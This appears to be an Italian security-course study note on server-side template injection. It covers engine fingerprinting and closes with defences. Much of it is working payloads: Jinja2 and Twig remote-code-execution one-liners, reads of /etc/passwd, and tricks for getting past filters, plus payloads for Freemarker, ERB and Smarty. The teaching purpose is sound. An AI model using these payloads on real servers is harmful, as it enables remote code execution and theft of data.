---
title: Server-Side Template Injection
tags:
  - cyberbootcamp
  - concetto
  - web-security
  - ssti
  - rce
---

# Server-Side Template Injection

> [!summary] In breve
> L'input dell'utente viene inserito nel **testo** del template invece che passato come dato: il template engine lo esegue, spesso fino all'RCE.

> [!info] Cos'è un template engine (e perché `{{7*7}}` è il test)
> Un template engine costruisce HTML unendo una parte fissa a dei dati: `{{ nome }}` è un **segnaposto** che il motore **valuta**. Dentro `{{ }}` non va solo una variabile, ma un'**espressione eseguita** sul server: `{{ 7*7 }}` → `49`. Da qui il test: se nella pagina compare `49`, il motore ha _eseguito_ l'input → c'è SSTI; se compare `{{ 7*7 }}` alla lettera, è trattato come testo → sicuro.
> - **Sicuro** — dato come argomento, template fisso: `render_template_string("Ciao {{ n }}", n=input)` → un eventuale `{{7*7}}` resta testo.
> - **Vulnerabile** — input concatenato nel template: `render_template_string("Ciao " + input)` → `{{7*7}}` viene eseguito.
> È lo stesso difetto di [[Path Traversal]] e injection: confine tra **dati** e **codice** non rispettato.

> [!note] La sintassi cambia col motore (così capisci quale c'è sotto)
> | Engine | Linguaggio | Test |
> |---|---|---|
> | Jinja2 | Python/Flask | `{{7*7}}` → 49 |
> | Twig | PHP | `{{7*7}}` → 49 |
> | Freemarker | Java | `${7*7}` → 49 |
> | ERB | Ruby | `<%= 7*7 %>` → 49 |

```php
$content = "<h3>Hi, $name!</h3>";      // vulnerabile: input nel template
$twig->createTemplate($content)->render();
// sicuro: template fisso "Hi, {{ name }}!" + ['name' => $name]
```

1. **Detection**: fuzzing con `${{<%[%'"}}%\` → errori, `500`.
2. **Identificazione**: `${7*7}`, `{{7*7}}`, poi `{{7*'7'}}` → `49` Twig, `7777777` Jinja2.
3. **Exploitation**:

> [!note] Fingerprint rapido — quale motore c'è sotto (manda in quest'ordine)
> | Mandi | Se torna | Motore probabile |
> |---|---|---|
> | `{{7*7}}` | `49` | Jinja2, Twig, Nunjucks |
> | `{{7*'7'}}` | `7777777` | **Jinja2** / Nunjucks (Python/JS) |
> | `{{7*'7'}}` | `49` | **Twig** (PHP) |
> | `${7*7}` | `49` | **Freemarker** / Velocity (Java) |
> | `<%= 7*7 %>` | `49` | **ERB** (Ruby) |
> | `#{7*7}` | `49` | Ruby (Slim/Pug) |
> | `{7*7}` | `49` | Smarty (PHP) |
> | tutti tornano letterali | — | non c'è template engine → cerca altra vuln |

| Engine | Payload                                                                          |
| ------ | -------------------------------------------------------------------------------- |
| Jinja2 | `{{ lipsum.__globals__.os.popen('id').read() }}` (RCE) · file read sotto                 |
| Twig   | `{{ ['id']\|map('system')\|join }}` · `{{ ['cat flag.txt']\|filter('system') }}` |
| Freemarker | `<#assign x="freemarker.template.utility.Execute"?new()>${ x("id") }`        |
| ERB    | `<%= IO.popen('ls').readlines() %>`                                              |
| Smarty | `` {php} echo `ls`; {/php} ``                                                    |

Payload: PayloadsAllTheThings.

> [!tip] Jinja2 → RCE: le one-liner che provi a memoria
> Jinja2 non ha `os` a portata: ci arrivi partendo da **un oggetto qualsiasi del contesto** e risalendo a `__globals__`. Prova queste in ordine, una basta:
> ```jinja2
> {{ lipsum.__globals__.os.popen('id').read() }}
> {{ cycler.__init__.__globals__.os.popen('id').read() }}
> {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
> {{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
> {{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
> ```
> Solo **lettura file** (più silenziosa): `{{ get_flashed_messages.__globals__.__builtins__.open("/etc/passwd").read() }}`.
>
> **Se filtrano `.` `_` `[` `]`** (sandbox/blacklist): sostituisci l'accesso agli attributi con il filtro `attr` e le stringhe con concatenazione:
> ```jinja2
> {{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')() }}
> {{ ()['__cl'+'ass__'] }}        {# spezzare __class__ se filtrano la parola #}
> ```
> `\x5f` è `_` esadecimale: aggira i filtri che cercano `__` letterale.

> [!tip] Twig → PHP: come si arriva all'RCE
> Twig **non ha** un `system()` nel linguaggio: l'RCE nasce perché alcuni filtri accettano il **nome di una funzione PHP come stringa** e la applicano. Sei tu a passargli `system` come se fosse un filtro — stesso schema di `$()` in bash: il motore ti lascia _nominare_ una funzione dell'host.
> - **Via affidabile (ogni versione)** — `map`/`filter` applicano una callback PHP a un array:
>   ```twig
>   {{ ['id']|map('system')|join }}
>   {{ ['cat flag.txt']|filter('system') }}
>   {{ ['/etc/passwd']|map('file_get_contents')|join }}   {# legge senza RCE #}
>   ```
> - **Classico storico (solo Twig 1.x)** — registri una callback per i filtri sconosciuti e poi la chiami:
>   ```twig
>   {{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
>   ```
>   Da **Twig 2.x/3.x** `_self` restituisce il template, non l'`Environment`: `_self.env` non esiste più e il payload muore → usa `map`/`filter`.
> - **Se filtrano `system`/`exec`**: prova `passthru`, `shell_exec`, `proc_open`, oppure spezza la stringa con la concatenazione `~` di Twig: `{{ ['id']|map("sys"~"tem") }}`.
> - **Solo lettura file** (quando `system` è bloccato): `file_get_contents` via `map`/`filter` spesso passa lo stesso.

> [!example] Usare il polyglot `${{<%[%'"}}%\` in una challenge (cosa vedi a schermo)
> **Dove**: in ogni campo che riflette o elabora il tuo input (ricerca, username, parametro URL, commento). **Mandi il polyglot** e guardi la risposta:
> - **Traceback col nome del motore** (es. `jinja2.exceptions.TemplateSyntaxError`) → SSTI _e_ motore confermati; tipico con debug attivo.
> - **`500 Internal Server Error`** generico → qualcosa ha provato a interpretarlo: SSTI probabile (debug spento).
> - **La stringa torna identica** come testo → quel campo non passa da un template engine.
>
> Funziona "su qualsiasi piattaforma" perché è un **poliglotta**: impacchetta la sintassi di più motori (`{{ }}`, `${ }`, `<% %>`, `[`, `%`, `'`, `"`, `\`), così almeno uno inizia a interpretarlo e la combinazione malformata genera un errore. È _detection_, non garanzia: "in most cases".
>
> **Conferma definitiva**: dopo l'errore manda `{{7*7}}` (o `${7*7}` / `<%= 7*7 %>` secondo il motore). Se compare **`49`**, il server _esegue_ codice → SSTI confermata. Prova il polyglot **prima** del `{{7*7}}`: copre tutti i motori in un colpo, mentre `{{7*7}}` da solo funziona solo con Jinja2/Twig.

> [!success] Difese
> - Passare l'input come **variabile**, mai concatenarlo nel testo del template.
> - Template **statici**, scritti dallo sviluppatore, non generati a runtime dall'input.
> - Se l'utente deve poter scegliere contenuto: **sandbox** del motore (Jinja2 `SandboxedEnvironment`), che blocca l'accesso agli attributi pericolosi (`__class__`, `__globals__`, …).

## Collegamenti

- **Concetti correlati**: [[Command Injection]] · [[Path Traversal]]
- **Mappa**: [[MOC - CyberBootCamp]]

> [!info] Approfondimento
> - [[01 - CB - Web Insecurity 1#Server-Side Template Injection (SSTI)|Lezione 1 — Server-Side Template Injection (SSTI)]]
> - [[01 - CB - Web Insecurity 1#A template (attackable™)|Lezione 1 — A template (attackable™)]]
> - [[01 - CB - Web Insecurity 1#Template injection: cheatsheet|Lezione 1 — Template injection: cheatsheet]]
> - [[01 - CB - Web Insecurity 1#Template injection: exploitation|Lezione 1 — Template injection: exploitation]]
